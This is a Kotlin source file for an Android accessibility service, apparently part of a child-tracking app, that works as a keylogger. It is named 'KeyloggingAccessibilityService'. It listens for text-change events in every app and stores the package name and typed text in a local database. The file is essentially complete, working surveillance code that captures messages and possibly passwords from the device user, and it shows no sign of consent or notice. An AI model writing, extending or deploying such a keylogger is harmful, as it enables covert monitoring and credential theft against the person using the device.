package com.example.device_tracker_child.services

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import com.example.device_tracker_child.utils.LocalDatabaseHelper

class KeyloggingAccessibilityService : AccessibilityService() {

    private lateinit var dbHelper: LocalDatabaseHelper

    override fun onCreate() {
        super.onCreate()
        dbHelper = LocalDatabaseHelper(applicationContext)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val packageName = event.packageName?.toString() ?: "unknown"
            val text = event.text.toString()
            
            if (text.isNotEmpty() && text != "[]") {
                saveKeystroke(packageName, text)
            }
        }
    }

    private fun saveKeystroke(packageName: String, content: String) {
        dbHelper.insertKeystroke(packageName, content)
    }

    override fun onInterrupt() {}
}
